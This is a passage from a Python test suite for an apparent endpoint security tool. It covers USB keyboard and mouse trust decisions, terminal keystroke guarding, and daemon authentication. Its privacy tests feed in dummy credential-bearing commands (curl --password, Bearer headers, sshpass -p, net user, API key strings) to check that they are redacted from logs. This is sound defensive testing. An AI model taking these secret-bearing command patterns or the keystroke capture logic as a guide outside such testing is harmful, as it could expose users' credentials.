            and get_usb_composite_root(d_noparent_a) is None
            and get_usb_composite_root(d_noparent_b) is None
        )

        with mon._lock:
            mon.handle_map[8101] = d1
            mon.handle_map[8102] = d2
            mon.untrusted_handles.update({8101, 8102})

        mon._handle_untrusted_found(d1, "UNTRUSTED")
        mon._handle_untrusted_found(d2, "UNTRUSTED")
        deadline = time.time() + 1.5
        while len(alerts) < 2 and time.time() < deadline:
            time.sleep(0.02)

        independent_two_alerts = (len(alerts) == 2)
        mon.apply_user_decision(d1, allow=True, persist=True)
        d2_still_untrusted = (
            store.evaluate_device(d1) == "ALLOW_ENROLLED"
            and store.evaluate_device(d2) == "UNTRUSTED"
            and not mon.is_handle_trusted(8102)
        )

        # Case B: Single composite dongle (MI_01 MOUSE + MI_00 KEYBOARD) + removal & reconnection transitions
        alerts.clear()
        comp_parent = r"USB\VID_3151&PID_3020\5&123456"
        mouse_desc = DeviceDescriptor(
            instance_id=r"HID\VID_3151&PID_3020&MI_01&COL01\6&AAA&0&0000",
            device_kind="MOUSE",
            transport="USB",
            vid="3151",
            pid="3020",
            friendly_name="Wireless 2.4G Dongle Mouse",
            usb_parent_id=comp_parent,
            parent_chain=(r"HID\VID_3151&PID_3020&MI_01&COL01\6&AAA&0&0000", comp_parent, r"USB\ROOT_HUB30\4&1"),
            h_device=8201,
        )
        kbd_desc = DeviceDescriptor(
            instance_id=r"HID\VID_3151&PID_3020&MI_00\6&BBB&0&0000",
            device_kind="KEYBOARD",
            transport="USB",
            vid="3151",
            pid="3020",
            friendly_name="Wireless 2.4G Dongle Keyboard",
            usb_parent_id=comp_parent,
            parent_chain=(r"HID\VID_3151&PID_3020&MI_00\6&BBB&0&0000", comp_parent, r"USB\ROOT_HUB30\4&1"),
            h_device=8202,
        )
        comp_root = get_usb_composite_root(kbd_desc)
        with mon._lock:
            mon.handle_map[8201] = mouse_desc
            mon.handle_map[8202] = kbd_desc
            mon.untrusted_handles.add(8202)
        mon._handle_untrusted_found(mouse_desc, "UNTRUSTED")
        mon._handle_untrusted_found(kbd_desc, "UNTRUSTED")
        deadline = time.time() + 1.5
        while len(alerts) < 1 and time.time() < deadline:
            time.sleep(0.02)
        time.sleep(0.1)

        siblings = mon.get_composite_siblings(mouse_desc)
        # Apply Allow Once (session-only) across both composite interfaces
        mon.apply_user_decision(kbd_desc, allow=True, persist=False)
        session_both_ok = mon.is_handle_trusted(8202) and store.evaluate_device(kbd_desc) == "UNTRUSTED"

        # Partial removal (only mouse detached): composite group stays tracked while keyboard remains attached
        mon._process_raw_removal(8201)
        partial_stays_tracked = (comp_root in mon._prompted_composite_keys)

        # Full removal (keyboard detached too): group + session allow reset completely
        mon._process_raw_removal(8202)
        full_cleanup_ok = (
            comp_root not in mon._prompted_composite_keys
            and not mon.is_handle_trusted(8202)
            and kbd_desc.instance_id.upper() not in mon._session_allowed
            and mouse_desc.instance_id.upper() not in mon._session_allowed
        )

        # Reconnection: re-inserting both re-locks fail-closed and raises 1 coalesced alert again
        alerts.clear()
        with mon._lock:
            mon.handle_map[8201] = mouse_desc
            mon.handle_map[8202] = kbd_desc
            mon.untrusted_handles.add(8202)
        mon._handle_untrusted_found(mouse_desc, "UNTRUSTED")
        mon._handle_untrusted_found(kbd_desc, "UNTRUSTED")
        deadline = time.time() + 1.5
        while len(alerts) < 1 and time.time() < deadline:
            time.sleep(0.02)
        time.sleep(0.1)
        replug_single_alert = (len(alerts) == 1 and alerts[0][0] == "KEYBOARD")

        # Persistent block -> detach -> replug retains BLOCKED status
        mon.apply_user_decision(kbd_desc, allow=False, persist=True)
        mon._process_raw_removal(8201)
        mon._process_raw_removal(8202)
        blocked_persist_ok = (
            store.evaluate_device(kbd_desc) == "BLOCKED"
            and store.evaluate_device(mouse_desc) == "BLOCKED"
        )

        ok = (
            isolated_roots_ok
            and independent_two_alerts
            and d2_still_untrusted
            and len(siblings) == 2
            and session_both_ok
            and partial_stays_tracked
            and full_cleanup_ok
            and replug_single_alert
            and blocked_persist_ok
        )
        return log_test(
            "Composite USB Coalescing, Isolation & Reconnect Lifecycle",
            ok,
            "SYNTHETIC_DESCRIPTORS",
            f"iso={isolated_roots_ok}, indep={independent_two_alerts}, d2_locked={d2_still_untrusted}, partial={partial_stays_tracked}, reset={full_cleanup_ok}, replug={replug_single_alert}, blk={blocked_persist_ok}",
        )


def test_full_privacy_audit_all_channels():
    """
    Tests:
    1. Metadata-only default audit logging (zero terminal commands stored by default).
    2. 8 independent single-secret test cases (not combined) across buffers, history,
       JSONL (with include_command=True), legacy logs, dashboard telemetry, and daemon.
    3. Sensitive-window keystroke suppression + narrow history retention cap (<= 5).
    4. Exception-handling privacy (malformed JSON / invalid fields / OS path errors).
    """
    import daemon.spectre_engine as se

    single_secret_cases = [
        ("cli_password_flag", "curl --password DummyFlagPass91 https://api.example.invalid", "DummyFlagPass91"),
        ("env_password_assign", "echo password=DummyAssignPwd82", "DummyAssignPwd82"),
        ("bearer_header", "curl -H 'Authorization: Bearer eyDummyBearerTok73' https://api.example.invalid", "eyDummyBearerTok73"),
        ("basic_header", "curl -H 'Authorization: Basic ZHVtbXlCYXNpYzY0' https://api.example.invalid", "ZHVtbXlCYXNpYzY0"),
        ("net_user_pwd", "net user testacct DummyNetPwd55", "DummyNetPwd55"),
        ("sshpass_pwd", "sshpass -p DummySshPwd46 ssh dev@example.invalid", "DummySshPwd46"),
        ("ps_securestring", "ConvertTo-SecureString 'DummySecStr37' -AsPlainText -Force", "DummySecStr37"),
        ("api_key_prefixes", "set OPENAI_KEY=sk-dummy0123456789abcdef0123 && set GH=ghp_dummyToken0123456789abcd && set G=AIzaDummyKey0123456789abcdef", "sk-dummy0123456789abcdef0123"),
    ]

    with tempfile.TemporaryDirectory() as tmpdir:
        audit_default_file = os.path.join(tmpdir, "audit_default.jsonl")
        audit_redacted_file = os.path.join(tmpdir, "audit_redacted.jsonl")

        # 1. Default Metadata-Only JSONL Audit check
        metadata_only_ok = True
        if IS_WINDOWS:
            import spectre_badusb_shield as shield
            rec = shield.emit_security_audit_event(
                source="PreEnterCommandGuard",
                decision="ALLOW",
                rule_hits=[],
                ml_score=0.01,
                heuristic_risk=0.005,
                analysis_coverage="CLI_REGEX_AND_UNCALIBRATED_ML",
                latency_ms=0.05,
                raw_command="ordinary_benign_cmd --flag sample_value_123",
                log_path=audit_default_file,
            )
            with open(audit_default_file, "r", encoding="utf-8") as f:
                raw_default = f.read()
            metadata_only_ok = (
                rec.get("privacy_mode") == "METADATA_ONLY"
                and rec.get("command_logged") is False
                and "ordinary_benign_cmd" not in raw_default
                and "sample_value_123" not in raw_default
            )

        # 2. Sensitive window suppression + history cap (<= 5 non-sensitive)
        guard = PreEnterCommandGuard(enable_file_guard=False)
        for ch in "MyPin9876":
            guard.handle_key_down(ord(ch.upper()), set(), now=0.5, context_override=(80, True, "KeePassXC - Password Prompt"), caps_override=False)
        sensitive_win_skipped = (len(guard._buffer) == 0)

        for ch in "S":
            guard.handle_key_down(ord(ch), set(), now=1.0, context_override=(50, False, ""), caps_override=False)
        non_term_empty = (len(guard._buffer) == 0)

        guard._last_hwnd = 77
        guard._buffer = list("secret_before_esc")
        guard.handle_key_down(VK_ESCAPE, set(), now=2.0, context_override=(77, True, "wt.exe"), caps_override=False)
        esc_wiped = (len(guard._buffer) == 0)

        for i in range(8):
            guard._last_hwnd = 91
            guard._buffer = list(f"git status --short #{i}")
            guard.handle_key_down(VK_RETURN, set(), now=5.0 + i, context_override=(91, True, "wt.exe"), caps_override=False)
        hist_capped_ok = (len(guard._history_by_hwnd.get(91, [])) <= 5)

        # 3. Independent single-secret redaction tests across EVERY format & EVERY channel
        failed_formats = []
        orig_inc_file = se.INCIDENT_FILE
        orig_history = list(se.INCIDENT_HISTORY)
        orig_logs = list(se.TELEMETRY_LOGS)
        orig_tot = se.TOTAL_EVENT_COUNT
        orig_threats = se.NEUTRALIZED_THREAT_COUNT
        orig_soar = se.SOAR_ENGINE
        se.INCIDENT_FILE = os.path.join(tmpdir, "inc_priv.json")
        se.SOAR_ENGINE = None

        try:
            for idx_s, (case_name, cmd_txt, needle) in enumerate(single_secret_cases):
                hwnd_s = 200 + idx_s
                guard._last_hwnd = hwnd_s
                guard._buffer = list(cmd_txt)
                v_s = guard.handle_key_down(VK_RETURN, set(), now=20.0 + idx_s, context_override=(hwnd_s, True, "wt.exe"), caps_override=False)
                if len(guard._buffer) != 0:
                    failed_formats.append(f"{case_name}:buffer_retained")
                if len(guard._history_by_hwnd.get(hwnd_s, [])) != 0:
                    failed_formats.append(f"{case_name}:history_retained")
                if hwnd_s in guard._pending_blocked_cmd:
                    failed_formats.append(f"{case_name}:pending_retained")
                if needle in sanitize_command_for_log(cmd_txt, max_len=500):
                    failed_formats.append(f"{case_name}:sanitize_leaked")

                se.record_threat_event("curl.exe", 9900 + idx_s, "PRIV_SINGLE", cmd_txt, action="BLOCK")
                daemon_txt = json.dumps(se.TELEMETRY_LOGS[0]) + json.dumps(se.INCIDENT_HISTORY[0])
                if needle in daemon_txt:
                    failed_formats.append(f"{case_name}:daemon_leaked")

                if IS_WINDOWS:
                    import spectre_badusb_shield as shield
                    from process_guard import ProcessThreat

                    shield.emit_security_audit_event(
                        source="PreEnterCommandGuard",
                        decision=v_s.decision,
                        rule_hits=v_s.rule_hits,
                        raw_command=cmd_txt,
                        log_path=audit_redacted_file,
                        include_command=True,
                    )
                    with open(audit_redacted_file, "r", encoding="utf-8") as f:
                        if needle in f.read():
                            failed_formats.append(f"{case_name}:jsonl_leaked")

                    orig_stdout = sys.stdout
                    buf_out = io.StringIO()
                    captured_tx = []
                    while not shield._dashboard_tx_queue.empty():
                        try:
                            shield._dashboard_tx_queue.get_nowait()
                        except Exception:
                            break
                    orig_put = shield._dashboard_tx_queue.put_nowait
                    orig_started = shield._dashboard_tx_started
                    orig_sec_file = shield.SECURITY_EVENTS_FILE
                    shield._dashboard_tx_queue.put_nowait = lambda p: captured_tx.append(p)
                    shield._dashboard_tx_started = True
                    shield.SECURITY_EVENTS_FILE = audit_redacted_file
                    try:
                        sys.stdout = buf_out
                        th = ProcessThreat(
                            pid=92000 + idx_s,
                            ppid=1,
                            name="powershell.exe",
                            parent_name="cmd.exe",
                            cmdline=cmd_txt,
                            reasons=["Single secret audit test"],
                            decision="WARN",
                        )
                        shield._on_rogue_process_warn(th)
                        shield._on_rogue_process_killed(th)
                    finally:
                        sys.stdout = orig_stdout
                        shield._dashboard_tx_queue.put_nowait = orig_put
                        shield._dashboard_tx_started = orig_started
                        shield.SECURITY_EVENTS_FILE = orig_sec_file

                    if needle in buf_out.getvalue():
                        failed_formats.append(f"{case_name}:stdout_leaked")
                    if needle in json.dumps(captured_tx):
                        failed_formats.append(f"{case_name}:tx_leaked")

            # 4. Exception-handling privacy test (malformed HTTP JSON & invalid numeric field carrying dummy secrets)
            srv = ThreadingHTTPServer(("127.0.0.1", 0), se.EnterpriseAPIHandler)
            port = srv.server_address[1]
            threading.Thread(target=srv.serve_forever, daemon=True).start()
            exc_leak = False
            try:
                base = f"http://127.0.0.1:{port}"
                tok = se.NODE_AUTH_TOKEN
                for payload_bytes, exc_secret in (
                    (b"{bad-json DummyJsonErrSecret999!", "DummyJsonErrSecret999!"),
                    (json.dumps({"pid": "DummyPidErrSecret888!"}).encode("utf-8"), "DummyPidErrSecret888!"),
                ):
                    req = urllib.request.Request(
                        base + "/api/v1/event",
                        data=payload_bytes,
                        headers={"Content-Type": "application/json", "X-Spectre-Token": tok},
                        method="POST",
                    )
                    try:
                        urllib.request.urlopen(req, timeout=3)
                    except urllib.error.HTTPError as err:
                        err_body = err.read().decode("utf-8", errors="ignore")
                        if exc_secret in err_body:
                            exc_leak = True
            finally:
                srv.shutdown()
                srv.server_close()

            # File guard OSError exception path with sensitive token inside non-existent path
            missing_sec = "sk-dummyMissingPathSecret1234567"
            miss_res = PreEnterCommandGuard(enable_file_guard=True).file_guard.inspect_file(
                os.path.join(tmpdir, f"{missing_sec}.ps1")
            )
            if miss_res.action != "ALLOW" or miss_res.analysis_coverage != "UNREADABLE":
                exc_leak = True
        finally:
            se.INCIDENT_FILE = orig_inc_file
            se.SOAR_ENGINE = orig_soar
            with se.STATE_LOCK:
                se.INCIDENT_HISTORY[:] = orig_history
                se.TELEMETRY_LOGS[:] = orig_logs
                se.TOTAL_EVENT_COUNT = orig_tot
                se.NEUTRALIZED_THREAT_COUNT = orig_threats

        ok = (
            metadata_only_ok
            and sensitive_win_skipped
            and non_term_empty
            and esc_wiped
            and hist_capped_ok
            and len(failed_formats) == 0
            and not exc_leak
        )
        return log_test(
            "Privacy Audit (Metadata Default, 8 Secrets, Exceptions)",
            ok,
            "REAL+SYNTHETIC_SECRETS",
            f"meta_default={metadata_only_ok}, sens_win_skip={sensitive_win_skipped}, hist_cap={hist_capped_ok}, single_fails={failed_formats}, exc_leak={exc_leak}",
        )


def test_daemon_security_and_non_fabricated_telemetry():
    import daemon.spectre_engine as se

    with tempfile.TemporaryDirectory() as tmpdir:
        orig_inc_file = se.INCIDENT_FILE
        orig_history = list(se.INCIDENT_HISTORY)
        orig_logs = list(se.TELEMETRY_LOGS)
        orig_tot = se.TOTAL_EVENT_COUNT
        orig_threats = se.NEUTRALIZED_THREAT_COUNT
        orig_sub_run = se.subprocess.run
        orig_soar = se.SOAR_ENGINE

        se.INCIDENT_FILE = os.path.join(tmpdir, "forensic_incidents.json")
        se.SOAR_ENGINE = None
        spawn_calls = []
        se.subprocess.run = lambda *a, **kw: spawn_calls.append(a[0] if a else None)

        srv = ThreadingHTTPServer(("127.0.0.1", 0), se.EnterpriseAPIHandler)
        port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            base = f"http://127.0.0.1:{port}"
            tok = se.NODE_AUTH_TOKEN

            codes = []
            for path in ("/api/v1/telemetry", "/events"):
                req = urllib.request.Request(base + path, headers={"Origin": "http://localhost:3000"})
                try:
                    urllib.request.urlopen(req, timeout=3)
                    codes.append(200)
                except urllib.error.HTTPError as e:
                    codes.append(e.code)
            origin_blocked = (codes == [401, 401])

            bad_codes = []
            for raw_b in (b"{not-json", json.dumps({"pid": "not-an-int"}).encode("utf-8")):
                req = urllib.request.Request(
                    base + "/api/v1/event",
                    data=raw_b,
                    headers={"Content-Type": "application/json", "X-Spectre-Token": tok},
                    method="POST",
                )
                try:
                    urllib.request.urlopen(req, timeout=3)
                    bad_codes.append(200)
                except urllib.error.HTTPError as e:
                    bad_codes.append(e.code)
            bad_rejected = (bad_codes == [400, 400])

            with se.STATE_LOCK:
                baseline_tot = se.TOTAL_EVENT_COUNT
                baseline_threats = se.NEUTRALIZED_THREAT_COUNT

            batch_tag = f"BATCH_{uuid.uuid4().hex[:8]}"

            def _post_ev(idx):
                body = {
                    "name": f"worker_{idx}",
                    "pid": 4000 + idx,
                    "rule": "TEST_PHASE1",
                    "desc": f"{batch_tag}_item_{idx}",
                }
                if idx == 4:
                    body["latency_us"] = 37.5
                req = urllib.request.Request(
                    base + "/api/v1/event",
                    data=json.dumps(body).encode("utf-8"),
                    headers={"Content-Type": "application/json", "X-Spectre-Token": tok},
                    method="POST",
                )
                with urllib.request.urlopen(req, timeout=3) as resp:
                    return resp.status

            with ThreadPoolExecutor(max_workers=5) as ex:
                statuses = list(ex.map(_post_ev, range(5)))

            req_tel = urllib.request.Request(base + "/api/v1/telemetry", headers={"X-Spectre-Token": tok})
            with urllib.request.urlopen(req_tel, timeout=3) as r_tel:
                tel = json.loads(r_tel.read().decode("utf-8"))

            batch_events = [
                x for x in tel["telemetry"]
                if x.get("rule_id") == "TEST_PHASE1" and batch_tag in str(x.get("threat_desc", ""))
            ]
            exact_count_ok = (len(batch_events) == 5)
            counter_delta_ok = (
                tel.get("total_events") == baseline_tot + 5
                and tel.get("total_threats") == baseline_threats + 5
            )
            unique_pairs = {(e.get("name"), e.get("pid"), e.get("threat_desc")) for e in batch_events}
            expected_pairs = {(f"worker_{i}", 4000 + i, f"{batch_tag}_item_{i}") for i in range(5)}
            unique_ids_ok = (unique_pairs == expected_pairs and len(unique_pairs) == 5)

            ev_by_pid = {e["pid"]: e for e in batch_events}
            per_item_latency_ok = (
                len(ev_by_pid) == 5
                and ev_by_pid[4004].get("latency_us") == 37.5
                and ev_by_pid[4004].get("latency_status") == "measured"
                and all(
                    ev_by_pid[4000 + i].get("latency_us") is None
                    and ev_by_pid[4000 + i].get("latency_status") == "Not Measured"
                    for i in range(4)
                )
            )
            with se.STATE_LOCK:
                inc_pids = {
                    inc.get("pid") for inc in se.INCIDENT_HISTORY
                    if batch_tag in str(inc.get("threat_type", ""))
                }
            incidents_complete_ok = (inc_pids == {4000, 4001, 4002, 4003, 4004})
            no_fake_14_8 = all(x.get("latency_us") != 14.8 for x in batch_events)
            no_ps_alert_spawn = not any(
                isinstance(cmd, (list, tuple)) and cmd and "powershell" in str(cmd[0]).lower()
                for cmd in spawn_calls
            )

            ok = (
                origin_blocked
                and bad_rejected
                and all(s == 200 for s in statuses)
                and exact_count_ok
                and counter_delta_ok
                and unique_ids_ok
                and per_item_latency_ok
                and incidents_complete_ok
                and no_fake_14_8
                and no_ps_alert_spawn
            )
            return log_test(
                "Daemon Token Auth, Exact 5/5 Concurrency & Latency",
                ok,
                "REAL_HTTP+MOCKED_SUBPROCESS",
                f"retained={len(batch_events)}/5, uniq={len(unique_pairs)}, inc={len(inc_pids)}/5, per_lat={per_item_latency_ok}, no_14_8={no_fake_14_8}",
            )
        finally:
            srv.shutdown()
            srv.server_close()
            se.subprocess.run = orig_sub_run
            se.SOAR_ENGINE = orig_soar
            se.INCIDENT_FILE = orig_inc_file
            with se.STATE_LOCK:
                se.INCIDENT_HISTORY[:] = orig_history
                se.TELEMETRY_LOGS[:] = orig_logs
                se.TOTAL_EVENT_COUNT = orig_tot
                se.NEUTRALIZED_THREAT_COUNT = orig_threats


def main() -> int:
    print("=" * 84)
    print(" SPECTREKERNEL PHASE 1 FINAL TARGETED VERIFICATION & RELIABILITY SUITE")
    print("=" * 84)
    results = [
        test_vbs_capability_separation_and_zero_fp(),
        test_ps1_honest_reporting_and_label_separation(),
        test_port_alone_never_terminates_dev_tools(),
        test_runtime_socket_review_and_daemon_port_observation(),
        test_allow_once_scoping_expiry_concurrency_and_tamper(),
        test_allow_once_daemon_consistency_and_inline_attribution(),
        test_composite_usb_coalescing_and_isolation(),
        test_full_privacy_audit_all_channels(),
        test_daemon_security_and_non_fabricated_telemetry(),
    ]
    print("=" * 84)
    passed = sum(1 for r in results if r)
    print(f" RESULT: {passed}/{len(results)} Phase 1 verification test suites passed.")
    return 0 if all(results) else 1


if __name__ == "__main__":
    sys.exit(main())
